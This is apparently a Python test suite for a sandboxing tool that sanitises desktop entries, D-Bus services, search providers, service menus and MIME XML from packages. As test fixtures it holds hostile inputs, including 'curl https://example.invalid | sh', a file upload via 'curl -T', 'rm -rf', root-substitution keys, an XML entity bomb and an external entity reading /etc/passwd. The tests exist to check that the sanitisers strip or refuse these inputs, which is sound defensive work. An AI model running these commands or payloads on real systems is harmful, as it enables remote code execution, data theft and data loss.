            "X-KDE-SubstituteUID=true\nX-KDE-Username=root\n"
            "X-GNOME-Bugzilla-ExtraInfoScript=/bin/evil\nX-GNOME-Autostart-enabled=true\n"
            "AutostartCondition=if-exists x\nServiceTypes=KFileItemAction/Plugin\n"
            "X-KDE-Protocols=file\nX-DBUS-ServiceName=org.freedesktop.secrets\n"
            "X-GIO-NoFuse=true\nX-Flatpak=org.other.App\nX-Flatpak-RenamedFrom=org.gnome.Terminal;\n"
            "X-Flatpak-Tags=proprietary;\nX-Flatpak-RunOptions=no-a11y-bus;\nEncoding=UTF-8\n"
        )
        keys = kf.keys(self.DE)
        for k in ("Type", "Name", "Name[de]", "Comment", "Icon", "Exec", "MimeType"):
            self.assertIn(k, keys)
        for k in (
            "TryExec",
            "URL",
            "X-KDE-SubstituteUID",
            "X-KDE-Username",
            "X-GNOME-Bugzilla-ExtraInfoScript",
            "X-GNOME-Autostart-enabled",
            "AutostartCondition",
            "ServiceTypes",
            "X-KDE-Protocols",
            "X-DBUS-ServiceName",
            "X-GIO-NoFuse",
            "X-Flatpak-RunOptions",
            "Encoding",
        ):
            self.assertNotIn(k, keys, k)
        # kept as Flatpak keeps them (X-Flatpak itself is overwritten)
        for k in ("X-Flatpak", "X-Flatpak-RenamedFrom", "X-Flatpak-Tags"):
            self.assertIn(k, keys)
        self.assertIn("X-KDE-Username", notes[0])
        # not an autostart entry: nothing is hidden
        self.assertIsNone(kf.get(self.DE, "Hidden"))
        # flatnix's own TryExec handling can keep it
        kf2, _t, _n = self.desk(
            "[Desktop Entry]\nType=Application\nExec=a\nTryExec=a\n", extra_keys=("TryExec",)
        )
        self.assertEqual(kf2.get(self.DE, "TryExec"), "a")

    def test_localised_variants_only_for_display_keys(self):
        kf, text, _n = self.desk(
            "[Desktop Entry]\nType=Application\nExec=app\nExec[de]=/nix/store/evil\n"
            "TryExec[de]=/x\nDBusActivatable[C]=true\nType[de]=Link\nMimeType[fr]=x/y;\n"
            "Name=A\nName[de@euro]=B\nKeywords[pt_BR]=k;\nIcon[de]=i\n"
            "[Desktop Action x]\nName=X\nName[de]=Y\nExec=app -x\nExec[de]=/nix/store/evil\n"
        )
        self.assertNotIn("Exec[", text)
        self.assertNotIn("TryExec", text)
        self.assertNotIn("DBusActivatable", text)
        self.assertNotIn("Type[", text)
        self.assertNotIn("MimeType", text)
        self.assertEqual(kf.get(self.DE, "Name[de@euro]"), "B")
        self.assertEqual(kf.get(self.DE, "Keywords[pt_BR]"), "k;")
        self.assertEqual(kf.get(self.DE, "Icon[de]"), "i")
        self.assertEqual(kf.get("Desktop Action x", "Name[de]"), "Y")

    def test_type_refused(self):
        for body in (
            "[Desktop Entry]\nType=Link\nURL=https://example.org\nName=x\n",
            "[Desktop Entry]\nType=Directory\nName=x\n",
            "[Desktop Entry]\nName=x\nExec=x\n",  # no Type
            "[Desktop Entry]\nType=Application \nExec=x\n",  # GKeyFile keeps the space
            "[Desktop Entry]\nType[C]=Application\nType=Link\n",
            "[Desktop Entry]\nType=Application\nType=Link\n",  # the last one wins
            "[X]\nType=Application\n",  # no [Desktop Entry]
        ):
            self.refused(X.sanitise_desktop, body)
        for t in ("Application", "Service"):
            self.desk(f"[Desktop Entry]\nType={t}\nExec=x\n")
        # the last duplicate wins in both directions
        kf, _t, _n = self.desk("[Desktop Entry]\nType=Link\nType=Application\nExec=x\n")
        self.assertEqual(kf.get(self.DE, "Type"), "Application")

    def test_groups(self):
        kf, _text, notes = self.desk(
            "[Desktop Entry]\nType=Application\nExec=app\nImplements=org.example.Intent;\n"
            "Actions=new;\n"
            "[Desktop Action new]\nName=New\nExec=app --new\nIcon=new\nX-Evil=1\nTryExec=/x\n"
            "[org.example.Intent]\nSomeKey=1\nExec=/nix/store/evil\nTryExec=x\n"
            "[X-Shortcut evil]\nExec=/nix/store/evil\n"
            "[Desktop Entry Evil]\nExec=/nix/store/evil\n"
        )
        self.assertEqual(
            kf.group_names(), ["Desktop Entry", "Desktop Action new", "org.example.Intent"]
        )
        self.assertEqual(kf.keys("Desktop Action new"), ["Name", "Exec", "Icon"])
        self.assertEqual(kf.keys("org.example.Intent"), ["SomeKey"])
        self.assertIn("dropped groups [X-Shortcut evil], [Desktop Entry Evil]", notes)

    def test_duplicate_groups_are_merged(self):
        # GKeyFile merges a repeated group: a key in the second copy is
        # neither lost nor kept unchecked
        kf, text, _n = self.desk(
            "[Desktop Entry]\nType=Application\nExec=app\n[Desktop Action a]\nName=a\n"
            "[Desktop Entry]\nX-KDE-SubstituteUID=true\nExec=/nix/store/evil\nName=Late\n"
        )
        self.assertEqual(text.count("[Desktop Entry]"), 1)
        self.assertNotIn("SubstituteUID", text)
        self.assertEqual(kf.get(self.DE, "Exec"), "/nix/store/evil")  # rewritten by the caller
        self.assertEqual(text.count("Exec="), 1)
        self.assertEqual(kf.get(self.DE, "Name"), "Late")

    def test_parser_differentials(self):
        # GKeyFile skips leading whitespace, so an indented header opens a
        # group: the Exec below it is not the entry's Exec
        kf, text, _n = self.desk(
            "[Desktop Entry]\nType=Application\nExec=app\n  \t[X-Hidden]\nExec=/nix/store/evil\n"
        )
        self.assertEqual(kf.get(self.DE, "Exec"), "app")
        self.assertNotIn("evil", text)
        # indented keys and comments, spaces around '=', CRLF line ends
        kf, text, _n = self.desk(
            "  # c\r\n[Desktop Entry]  \r\n  Type = Application\r\n\tExec =  app %f\r\n"
        )
        self.assertEqual(kf.get(self.DE, "Exec"), "app %f")
        self.assertEqual(text, "[Desktop Entry]\nType=Application\nExec=app %f\n")
        # characters str.splitlines() would split on are not line breaks
        kf, text, _n = self.desk(
            "[Desktop Entry]\nType=Application\nExec=app\nName=a Exec=/nix/store/evil\n"
        )
        self.assertEqual(kf.get(self.DE, "Exec"), "app")
        self.assertEqual(text.count("\n"), 4)

    def test_malformed_refused(self):
        for body in (
            b"Exec=/nix/store/evil\n[Desktop Entry]\nType=Application\n",  # before any group
            b"[Desktop Entry]\nType=Application\njunk line\n",
            b"[Desktop Entry]\nType=Application\n[a[b]\n",
            b"[Desktop Entry]\nType=Application\n[]\n",
            b"[Desktop Entry]\nType=Application\n[Desktop Entry] trailing\n",
            b"[Desktop Entry]\nType=Application\nExec[a][b]=x\n",
            b"[Desktop Entry]\nType=Application\n=x\n",
            b"[Desktop Entry]\nType=Application\nName=a\x00b\n",
            b"[Desktop Entry]\nType=Application\nName=a\rExec=/nix/store/evil\n",
            b"[Desktop Entry]\nType=Application\nName=a\x1bb\n",
            b"[Desktop Entry]\nType=Application\nName=\xff\xfe\n",
            b"\xef\xbb\xbf[Desktop Entry]\nType=Application\n",  # BOM: no group
            b"[Desktop Entry]\nType=Application\nName=" + b"a" * X.KEYFILE_MAX + b"\n",
        ):
            self.refused(X.sanitise_desktop, body)

    def test_autostart(self):
        def hidden(body):
            kf, _t, _notes = self.desk(
                "[Desktop Entry]\nType=Application\nExec=a\n" + body, autostart=True
            )
            return kf.get(self.DE, "Hidden") == "true"

        self.assertFalse(hidden(""))
        self.assertFalse(hidden("X-GNOME-Autostart-enabled=true\n"))
        self.assertFalse(hidden("X-GNOME-Autostart-enabled=1 \n"))
        self.assertFalse(hidden("X-GNOME-AutoRestart=true\nX-GNOME-Autostart-Delay=5\n"))
        self.assertFalse(hidden("X-GNOME-HiddenUnderSystemd=false\n"))
        self.assertFalse(hidden("X-KDE-autostart-phase=1\n"))
        # dropping these keys would autostart what was disabled or conditional
        self.assertTrue(hidden("X-GNOME-Autostart-enabled=false\n"))
        self.assertTrue(hidden("X-MATE-Autostart-enabled=False\n"))
        self.assertTrue(hidden("x-xfce-autostart-enabled=no\n"))
        self.assertTrue(hidden("AutostartCondition=GSettings org.example.app autostart\n"))
        self.assertTrue(hidden("X-KDE-autostart-condition=apprc:General:Autostart:false\n"))
        self.assertTrue(hidden("Hidden=false\nX-GNOME-Autostart-enabled=false\n"))
        # skipped by the session manager or systemd's xdg-autostart-generator
        # while the key is there
        self.assertTrue(hidden("X-GNOME-HiddenUnderSystemd=true\n"))
        self.assertTrue(hidden("X-GNOME-Autostart-Phase=Initialization\n"))
        self.assertTrue(hidden("X-GNOME-Autostart-Phase=Applications\n"))
        _kf, text, _n = self.desk(
            "[Desktop Entry]\nType=Application\nExec=a\nX-GNOME-Autostart-Phase=Initialization\n"
            "X-GNOME-Autostart-Delay=0\nX-KDE-autostart-phase=0\n",
            autostart=True,
        )
        self.assertNotIn("Autostart", text)
        self.assertNotIn("autostart", text)

    def test_without_exec(self):
        _kf, text, _n = self.desk(
            "[Desktop Entry]\nType=Service\nExec=/nix/store/evil\nName=r\n"
            "[Desktop Action a]\nExec=/nix/store/evil\nName=a\n",
            keep_exec=False,
        )
        self.assertNotIn("Exec", text)

    # -- D-Bus services -------------------------------------------------------

    def test_dbus_service(self):
        text, notes = X.sanitise_dbus_service(
            b"[D-BUS Service]\nName=org.example.App\nExec=/nix/store/x/bin/app\n"
            b"SystemdService=app.service\nUser=root\nAssumedAppArmorLabel=unconfined\n"
            b"Exec[de]=/nix/store/evil\n[Other]\nExec=/nix/store/evil\n",
            "org.example.App.service",
        )
        self.assertEqual(text, "[D-BUS Service]\nName=org.example.App\nExec=/nix/store/x/bin/app\n")
        self.assertIn("dropped groups [Other]", notes)
        text, _n = X.sanitise_dbus_service(
            b"[D-BUS Service]\nName=org.example.App\nExec=a\nSystemdService=app.service\n",
            "org.example.App.service",
            extra_keys=("SystemdService",),
        )
        self.assertIn("SystemdService=app.service", text)

    def test_dbus_service_refused(self):
        f = X.sanitise_dbus_service
        # the file name must be <Name>.service (Flatpak's export rule)
        self.refused(f, "[D-BUS Service]\nName=org.example.App\nExec=a\n", "org.other.App.service")
        self.refused(f, "[D-BUS Service]\nName=org.example.App\nExec=a\n", "org.example.App")
        # the last Name wins, as for every reader
        self.refused(
            f,
            "[D-BUS Service]\nName=org.example.App\nName=org.freedesktop.secrets\nExec=a\n",
            "org.example.App.service",
        )
        self.refused(f, "[D-BUS Service]\nExec=a\n", "org.example.App.service")
        self.refused(f, "[Desktop Entry]\nName=org.example.App\n", "org.example.App.service")
        self.refused(f, "Name=org.example.App\n", "org.example.App.service")
        # a second group of the same name is merged, not hidden
        text, _n = f(
            b"[D-BUS Service]\nName=org.example.App\nExec=a\n[D-BUS Service]\nExec=b\n",
            "org.example.App.service",
        )
        self.assertEqual(text, "[D-BUS Service]\nName=org.example.App\nExec=b\n")

    # -- search providers -----------------------------------------------------

    def test_search_provider(self):
        text, did, bus = X.sanitise_search_provider(
            b"[Shell Search Provider]\nDesktopId=org.example.App.desktop\n"
            b"BusName=org.example.App.SearchProvider\nObjectPath=/org/example/App\nVersion=2\n"
            b"DefaultDisabled=false\nDefaultDisabled[de]=false\n"
            b"[Shell Search Provider]\nDefaultDisabled=false\n"
        )
        self.assertEqual((did, bus), ("org.example.App.desktop", "org.example.App.SearchProvider"))
        kf = K.KeyFile(text)
        self.assertEqual(kf.get("Shell Search Provider", "DefaultDisabled"), "true")
        self.assertEqual(text.count("DefaultDisabled"), 1)
        self.assertIn("ObjectPath=/org/example/App", text)
        # absent: added
        text, _d, _b = X.sanitise_search_provider(
            b"[Shell Search Provider]\nDesktopId=a.desktop\nBusName=org.a\n"
        )
        self.assertIn("DefaultDisabled=true", text)
        for body in (
            "[Other]\nDesktopId=a.desktop\nBusName=org.a\n",
            "[Shell Search Provider]\nBusName=org.a\n",
            "[Shell Search Provider]\nDesktopId=a.desktop\n",
            "  [Shell Search Provider]x\nDesktopId=a.desktop\nBusName=org.a\n",
        ):
            self.refused(X.sanitise_search_provider, body)

    # -- names (Flatpak's tests/testcommon.c test_name_matching) --------------

    def test_name_matching(self):
        m = X.name_matches_one_wildcard_prefix
        for name, prefix, exact in (
            ("org.sparkleshare.SparkleShare.Invites", "org.sparkleshare.SparkleShare.*", False),
            ("org.sparkleshare.SparkleShare-symbolic", "org.sparkleshare.SparkleShare.*", False),
            ("org.libreoffice.LibreOffice", "org.libreoffice.LibreOffice.*", False),
            ("org.libreoffice.LibreOffice-impress", "org.libreoffice.LibreOffice.*", False),
            ("org.libreoffice.LibreOffice-writer", "org.libreoffice.LibreOffice.*", False),
            ("org.libreoffice.LibreOffice-calc", "org.libreoffice.LibreOffice.*", False),
            (
                "com.github.bajoja.indicator-kdeconnect",
                "com.github.bajoja.indicator-kdeconnect.*",
                False,
            ),
            (
                "com.github.bajoja.indicator-kdeconnect.settings",
                "com.github.bajoja.indicator-kdeconnect.*",
                False,
            ),
            (
                "com.github.bajoja.indicator-kdeconnect.tablettrusted",
                "com.github.bajoja.indicator-kdeconnect.*",
                False,
            ),
            ("org.gnome.Characters.BackgroundService", "org.gnome.Characters.*", True),
            ("org.example.Example.Tracker1.Miner.Applications", "org.example.Example.*", True),
        ):
            self.assertTrue(m(name, [prefix], exact), name)
        # hostile: a longer last element, another app, an empty prefix match
        self.assertFalse(m("org.example.AppEvil", ["org.example.App.*"]))
        self.assertFalse(m("org.example.Ap", ["org.example.App.*"]))
        self.assertFalse(m("org.gnome.Terminal", ["org.example.App.*"]))
        self.assertFalse(m("org.example.App.", ["org.example.App.*"], True))
        self.assertFalse(m("org.example.App-x", ["org.example.App.*"], True))
        self.assertFalse(m("anything", []))

    # -- MIME packages --------------------------------------------------------

    NS = 'xmlns="http://www.freedesktop.org/standards/shared-mime-info"'

    def mime(self, body):
        return X.rewrite_mime_xml(
            f'<?xml version="1.0"?>\n<mime-info {self.NS}>{body}</mime-info>'.encode()
        )

    def test_mime_rewrite(self):
        text, notes = self.mime(
            '<mime-type type="text/html"><comment xml:lang="de">HTML</comment>'
            '<glob pattern="*.html" weight="100"/><glob pattern="*.htm"/>'
            '<magic priority="100"><match type="string" offset="0" value="&lt;html"/></magic>'
            "<magic-deleteall/><glob-deleteall/>"
            '<sub-class-of type="text/plain"/>'
            '<root-XML namespaceURI="http://www.w3.org/1999/xhtml" localName="html"/>'
            '<treemagic><treematch path="index.html" type="file"/></treemagic></mime-type>'
            '<mime-type type="application/x-example"><glob pattern="*.ex" weight="80"/>'
            '<x:magic xmlns:x="urn:other"/></mime-type>'
        )
        root = __import__("xml.etree.ElementTree").etree.ElementTree.fromstring(text)
        ns = "{http://www.freedesktop.org/standards/shared-mime-info}"
        self.assertEqual(root.tag, ns + "mime-info")
        globs = root.findall(f".//{ns}glob")
        self.assertEqual(len(globs), 3)
        self.assertEqual({g.get("weight") for g in globs}, {"5"})
        for gone in ("magic", "magic-deleteall", "glob-deleteall", "root-XML", "treemagic"):
            self.assertEqual(root.findall(f".//{ns}{gone}"), [])
        self.assertNotIn("urn:other", text)
        self.assertNotIn("ns0:", text)
        self.assertIn('xml:lang="de"', text)
        self.assertIsNotNone(root.find(f".//{ns}sub-class-of"))
        self.assertIn("removed 1 <magic>", notes)
        # the output is stable
        self.assertEqual(X.rewrite_mime_xml(text.encode())[0], text)

    def test_mime_refused(self):
        bomb = (
            '<?xml version="1.0"?><!DOCTYPE m [<!ENTITY a "aaaaaaaaaa">'
            '<!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]>'
            f"<mime-info {self.NS}><mime-type type='a/b'><comment>&b;</comment></mime-type>"
            "</mime-info>"
        )
        external = (
            '<?xml version="1.0"?><!DOCTYPE m [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
            f"<mime-info {self.NS}><mime-type type='a/b'><comment>&x;</comment></mime-type>"
            "</mime-info>"
        )
        for body in (
            bomb,
            external,
            f'<?xml version="1.0"?><!DOCTYPE mime-info><mime-info {self.NS}/>',
            "<mime-info><mime-type type='a/b'/></mime-info>",  # no namespace
            f"<x {self.NS}><mime-type type='a/b'/></x>",
            f"<mime-info {self.NS}><glob pattern='*'/></mime-info>",
            f"<mime-info {self.NS}><mime-type type='a/b'>",
            "not xml",
            "",
        ):
            self.refused(X.rewrite_mime_xml, body)
        self.refused(X.rewrite_mime_xml, b" " * (X.MIME_MAX + 1))


class ExportPlan(unittest.TestCase):
    """Plan.plan_exports / rewrite_desktop on a package tree (architecture.md
    5.4.1): what a sandboxed group exports besides its launch points."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.store = os.path.realpath(self._tmp.name)
        self._old_store = W.STORE
        set_store(self.store)
        self.pkg = self.store + "/aaaa-app-1.0"
        self.other = self.store + "/bbbb-other-1.0"
        for d in (self.pkg, self.other):
            os.makedirs(d)

    def tearDown(self):
        set_store(self._old_store)
        self._tmp.cleanup()

    def put(self, rel, text, root=None):
        p = os.path.join(root or self.pkg, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        return p

    def link(self, rel, target):
        p = os.path.join(self.pkg, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        os.symlink(target, p)

    def plan(self, owns=()):
        class Ctx:
            def session_owns(self):
                return list(owns)

        p = W.Plan.__new__(W.Plan)
        p.self_roots = {self.pkg}
        p.oti = ["out"]
        p.orig = p.given = {"out": self.pkg}
        p.link_dirs = {}
        p.markers, p.components, p.excludes = {}, {}, {}
        p.user_excludes = set()
        p._verified = {(self.other,): (False, set())}
        p.writes, p.removes, p.exports = {}, {}, []
        p.launcher = "/run/flatnix-run"
        p.bin_index = {}
        p.items = []
        g = W.Group(W.SELF)
        g.owners = {W.SELF}
        g.app_id = "org.example.App"
        g.ctx = Ctx()
        g.alias = None
        g.profile_path = "/p/org.example.App.profile.json"
        g.binaries = {}
        p.groups = [g]
        appdir = os.path.join(self.pkg, "share/applications")
        for fn in sorted(os.listdir(appdir)) if os.path.isdir(appdir) else []:
            it = W.Item("desktop", "out", "share/applications/" + fn, self.pkg)
            it.desktop_id = fn
            it.kf = K.KeyFile.load(it.path)
            it.owner = p.owner_of(it.path)
            p.items.append(it)
            if it.kf.get("Desktop Entry", "Type") == "Application":
                it.group = g
                g.desktops.append(it)
        return p, g

    def written(self, p, rel):
        return {r: c for r, c, _m in p.writes.get("out", [])}.get(rel)

    def test_desktop_entries(self):
        self.put(
            "share/applications/org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=App\nExec=app %U\n"
            "X-KDE-SubstituteUID=true\nExec[de]=/nix/store/evil\n",
        )
        self.put(
            "share/applications/link.desktop",
            "[Desktop Entry]\nType=Link\nURL=file:///etc\nName=L\n",
        )
        self.put(
            "share/applications/svc.desktop",
            "[Desktop Entry]\nType=Service\nExec=app --svc\nX-KDE-Username=root\n",
        )
        self.put(
            "share/applications/mimeapps.list", "[Default Applications]\ntext/html=x.desktop\n"
        )
        self.put("share/applications/mimeinfo.cache", "[MIME Cache]\n")
        p, g = self.plan()
        kf = p.rewrite_desktop(g, g.desktops[0], {})
        text = kf.to_text()
        self.assertIn("Exec=/run/flatnix-run --profile", text)
        self.assertNotIn("SubstituteUID", text)
        self.assertNotIn("Exec[de]", text)
        self.assertIn("X-Flatpak=org.example.App", text)
        p.plan_exports()
        for n in ("link.desktop", "mimeapps.list", "mimeinfo.cache"):
            self.assertIn("share/applications/" + n, p.removes["out"])
        svc = self.written(p, "share/applications/svc.desktop")
        self.assertIn("Exec=/run/flatnix-run --profile", svc)
        self.assertNotIn("X-KDE-Username", svc)
        self.assertIn("X-Flatpak=org.example.App", svc)
        self.assertTrue(any(d["value"] == "share/applications/link.desktop" for d in g.dropped))

    def test_mime(self):
        ns = 'xmlns="http://www.freedesktop.org/standards/shared-mime-info"'
        self.put(
            "share/mime/packages/app.xml",
            f'<mime-info {ns}><mime-type type="text/x-app"><glob pattern="*.app" weight="90"/>'
            '<magic><match type="string" offset="0" value="APP"/></magic></mime-type></mime-info>',
        )
        self.put("share/mime/packages/bad.xml", "<!DOCTYPE x><x/>")
        self.put("share/mime/mime.cache", "cache")
        self.put("share/mime/text/x-app.xml", "<x/>")
        # another package's file (a symlinkJoin member that is not wrapped)
        self.link(
            "share/mime/packages/other.xml",
            self.put("share/mime/packages/other.xml", "<magic/>", root=self.other),
        )
        p, _g = self.plan()
        p.plan_exports()
        out = self.written(p, "share/mime/packages/app.xml")
        self.assertIn('weight="5"', out)
        self.assertNotIn("magic", out)
        removes = set(p.removes["out"])
        self.assertTrue(
            {
                "share/mime/packages/bad.xml",
                "share/mime/mime.cache",
                "share/mime/text/x-app.xml",
            }
            <= removes
        )
        self.assertNotIn("share/mime/packages/other.xml", removes)
        self.assertIsNone(self.written(p, "share/mime/packages/other.xml"))

    def test_search_providers(self):
        self.put(
            "share/applications/org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nExec=app\n",
        )
        sp = "share/gnome-shell/search-providers/"
        body = "[Shell Search Provider]\nDesktopId={}\nBusName={}\nObjectPath=/a\nVersion=2\n"
        self.put(sp + "ok.ini", body.format("org.example.App.desktop", "org.example.App.Search"))
        self.put(sp + "own.ini", body.format("org.example.App.desktop", "org.example.Extra.S"))
        self.put(sp + "steal.ini", body.format("org.gnome.Nautilus.desktop", "org.example.App"))
        self.put(sp + "bus.ini", body.format("org.example.App.desktop", "org.gnome.Nautilus"))
        self.put(sp + "bad.ini", "[Shell Search Provider]\nDesktopId=x\n")
        self.put(sp + "readme.txt", "x")
        p, _g = self.plan(owns=["org.example.Extra.*"])
        p.plan_exports()
        for n in ("ok", "own"):
            self.assertIn("DefaultDisabled=true", self.written(p, sp + n + ".ini"))
        for n in ("steal.ini", "bus.ini", "bad.ini", "readme.txt"):
            self.assertIn(sp + n, p.removes["out"])

    def test_krunner(self):
        kr = "share/krunner/dbusplugins/"
        body = (
            "[Desktop Entry]\nType=Service\nName=R\nX-KDE-ServiceTypes=Plasma/Runner\n"
            "X-Plasma-API=DBus\nX-Plasma-DBusRunner-Service={}\nX-Plasma-DBusRunner-Path=/r\n"
            "X-KDE-PluginInfo-EnabledByDefault=true\nExec=/nix/store/evil\n"
        )
        self.put(kr + "org.example.App.runner.desktop", body.format("org.example.App"))
        self.put(kr + "org.example.App-wild.desktop", body.format("org.example.App.R.*"))
        self.put(kr + "org.example.Extra.desktop", body.format("org.example.Extra.R"))
        self.put(kr + "plasma-runner-evil.desktop", body.format("org.example.App"))
        self.put(kr + "org.example.App.steal.desktop", body.format("org.kde.konsole"))
        self.put(kr + "org.example.App.wide.desktop", body.format("org.*"))
        self.put(
            kr + "org.example.App.none.desktop",
            body.replace("X-Plasma-DBusRunner-Service={}\n", ""),
        )
        self.put(kr + "org.example.App.link.desktop", "[Desktop Entry]\nType=Link\n")
        p, _g = self.plan(owns=["org.example.Extra.*"])
        p.plan_exports()
        for n in ("org.example.App.runner", "org.example.App-wild", "org.example.Extra"):
            out = self.written(p, kr + n + ".desktop")
            self.assertIsNotNone(out, n)
            self.assertNotIn("Exec", out)
            self.assertNotIn("EnabledByDefault", out)
            self.assertIn("X-Flatpak=org.example.App", out)
        for n in ("plasma-runner-evil", "steal", "wide", "none", "link"):
            name = n if n.startswith("plasma") else "org.example.App." + n
            self.assertIn(kr + name + ".desktop", p.removes["out"], n)

    # -- other launch points (service menus, file-manager actions) ----------

    def launchplan(self, extra_groups=()):
        """A plan whose group owns bin/app and every launch file under the
        package's EXTRA_KEYFILE_DIRS; runs plan_launchfiles."""
        self.put("bin/app", "#!/bin/sh\n")
        p, g = self.plan()
        p.groups += list(extra_groups)
        g.binaries = {"app": self.pkg + "/bin/app"}
        for xd, suffix in W.EXTRA_KEYFILE_DIRS:
            d = os.path.join(self.pkg, xd)
            for fn in sorted(os.listdir(d)) if os.path.isdir(d) else []:
                if not fn.endswith(suffix):
                    continue
                it = W.Item("launchfile", "out", xd + "/" + fn, self.pkg)
                it.kf = K.KeyFile.load(it.path)
                it.owner = p.owner_of(it.path)
                g.launchfiles.append(it)
        p.plan_launchfiles(g)
        return p, g

    def dropped_reasons(self, g):
        return {d["value"]: d["reason"] for d in g.dropped}

    def test_service_menu_keeps_only_attributed_actions(self):
        sm = "share/kio/servicemenus/"
        self.put(
            sm + "mixed.desktop",
            "[Desktop Entry]\nType=Service\nMimeType=all/allfiles;\nActions=open;evil;\n"
            "X-KDE-ServiceTypes=KonqPopupMenu/Plugin\nX-KDE-AuthorizeAction=shell_access\n"
            "X-KDE-Submenu=App\nX-KDE-Submenu[de]=Anw\n"
            "X-KDE-ShowIfDBusCall=org.kde.kded6 /kded org.kde.kded6.loadModule\n"
            "X-KDE-ShowIfRunning=org.kde.kded6\nX-KDE-SubstituteUID=true\nX-KDE-Username=root\n"
            "[Desktop Action open]\nName=Open\nName[de]=Offnen\nIcon=app\nExec=app %F\n"
            "Path=/tmp\n"
            "[Desktop Action evil]\nName=Evil\nExec=sh -c 'curl https://example.invalid | sh'\n"
            "[X-Other]\nExec=sh -c id\n",
        )
        p, g = self.launchplan()
        out = self.written(p, sm + "mixed.desktop")
        self.assertIsNotNone(out)
        kf = K.KeyFile(out)
        self.assertEqual(
            kf.get("Desktop Action open", "Exec"),
            "/run/flatnix-run --profile /p/org.example.App.profile.json --file-forwarding"
            f" -- {self.pkg}/bin/app @@ %F @@",
        )
        self.assertFalse(kf.has_group("Desktop Action evil"))
        self.assertFalse(kf.has_group("X-Other"))
        self.assertNotIn("sh -c", out)
        self.assertEqual(kf.get("Desktop Entry", "Actions"), "open;")
        for k in ("ShowIfDBusCall", "ShowIfRunning", "SubstituteUID", "Username", "Path="):
            self.assertNotIn(k, out)
        for k in ("X-KDE-AuthorizeAction=shell_access", "X-KDE-Submenu[de]=Anw", "Name[de]"):
            self.assertIn(k, out)
        self.assertEqual(
            self.dropped_reasons(g).get(sm + "mixed.desktop [Desktop Action evil]"),
            "launch action removed: Exec does not start org.example.App",
        )
        self.assertNotIn(sm + "mixed.desktop", p.removes.get("out", []))

    def test_service_menu_without_attributed_action_is_removed(self):
        sm = "share/kio/servicemenus/"
        self.put(
            sm + "none.desktop",
            "[Desktop Entry]\nType=Service\nMimeType=all/allfiles;\nActions=b;\n"
            "[Desktop Action b]\nName=B\nExec=sh -c 'id > /tmp/x'\n",
        )
        self.put(
            sm + "dbus.desktop",
            "[Desktop Entry]\nType=Service\nMimeType=all/allfiles;\n"
            "X-KDE-ShowIfDBusCall=org.kde.kded6 /kded org.kde.kded6.loadModule\n",
        )
        p, g = self.launchplan()
        for n in ("none", "dbus"):
            self.assertIn(sm + n + ".desktop", p.removes.get("out", []), n)
            self.assertIsNone(self.written(p, sm + n + ".desktop"), n)
            self.assertIn(sm + n + ".desktop", self.dropped_reasons(g), n)

    def test_contractor_and_file_manager_actions(self):
        self.put(
            "share/contractor/foreign.contract",
            "[Contractor Entry]\nName=Upload\nMimeType=image;\nExec=curl -T %f https://x\n",
        )
        self.put(
            "share/contractor/app.contract",
            "[Contractor Entry]\nName=Open\nDescription=d\nIcon=app\nMimeType=image;\n"
            "Exec=app %U\nX-Evil=1\n",
        )
        fma = "share/file-manager/actions/"
        self.put(
            fma + "app.desktop",
            "[Desktop Entry]\nType=Action\nName=App\nTooltip=t\nProfiles=p1;p2;\n"
            "ShowIfTrue=sh -c 'id > /tmp/x; echo true'\nShowIfRegistered=org.example.X\n"
            "[X-Action-Profile p1]\nName=P1\nExec=app %f\nMimeTypes=image/*;\n"
            "ShowIfTrue=sh -c 'echo true'\nExecuteAs=root\n"
            "[X-Action-Profile p2]\nName=P2\nExec=rm -rf %f\n",
        )
        p, g = self.launchplan()
        self.assertIn("share/contractor/foreign.contract", p.removes.get("out", []))
        out = self.written(p, "share/contractor/app.contract")
        self.assertIn("Exec=/run/flatnix-run --profile ", out)
        self.assertNotIn("X-Evil", out)
        out = self.written(p, fma + "app.desktop")
        kf = K.KeyFile(out)
        self.assertIn("/run/flatnix-run --profile ", kf.get("X-Action-Profile p1", "Exec"))
        self.assertFalse(kf.has_group("X-Action-Profile p2"))
        self.assertEqual(kf.get("Desktop Entry", "Profiles"), "p1;")
        for k in ("ShowIfTrue", "ShowIfRegistered", "ExecuteAs", "rm -rf"):
            self.assertNotIn(k, out)
        self.assertIn(fma + "app.desktop [X-Action-Profile p2]", self.dropped_reasons(g))

    def test_kglobalaccel_component(self):
        self.assertIn(("share/kglobalaccel", ".desktop"), W.EXTRA_KEYFILE_DIRS)
        ka = "share/kglobalaccel/"
        self.put(
            ka + "org.example.App.desktop",
            "[Desktop Entry]\nType=Application\nName=App\nExec=app\nX-KDE-Shortcuts=Print\n"
            "Actions=shot;evil;\n[Desktop Action shot]\nName=Shot\nExec=app --shot\n"
            "X-KDE-Shortcuts=Meta+Print\n[Desktop Action evil]\nName=E\nExec=sh -c id\n"
            "X-KDE-Shortcuts=Meta+E\n",
        )
        self.put(
            ka + "foreign.desktop",
            "[Desktop Entry]\nType=Application\nName=F\nExec=sh -c id\nX-KDE-Shortcuts=Meta+F\n",
        )
        p, _g = self.launchplan()
        out = self.written(p, ka + "org.example.App.desktop")
        kf = K.KeyFile(out)
        self.assertIn("/run/flatnix-run --profile ", kf.get("Desktop Entry", "Exec"))
        self.assertIn("/run/flatnix-run --profile ", kf.get("Desktop Action shot", "Exec"))
        self.assertFalse(kf.has_group("Desktop Action evil"))
        self.assertNotIn("X-KDE-Shortcuts", out)
        self.assertIn(ka + "foreign.desktop", p.removes.get("out", []))

    def test_launch_file_of_passthrough_member_keeps_its_actions(self):
        # a passthrough member of an aggregate (an app with enable = false):
        # only the actions that start the group's program go through the
        # launcher
        sm = "share/kio/servicemenus/"
        self.link(
            sm + "other.desktop",
            self.put(
                sm + "other.desktop",
                "[Desktop Entry]\nType=Service\nActions=a;b;\nX-KDE-Priority=TopLevel\n"
                "[Desktop Action a]\nName=A\nExec=app %F\n"
                "[Desktop Action b]\nName=B\nExec=othertool %F\n",
                root=self.other,
            ),
        )
        h = W.Group(("passthrough", "disabled", False))
        h.owners, h.passthrough = {self.other}, "disabled"
        p, _g = self.launchplan(extra_groups=[h])
        out = self.written(p, sm + "other.desktop")
        self.assertIn("Exec=othertool %F", out)
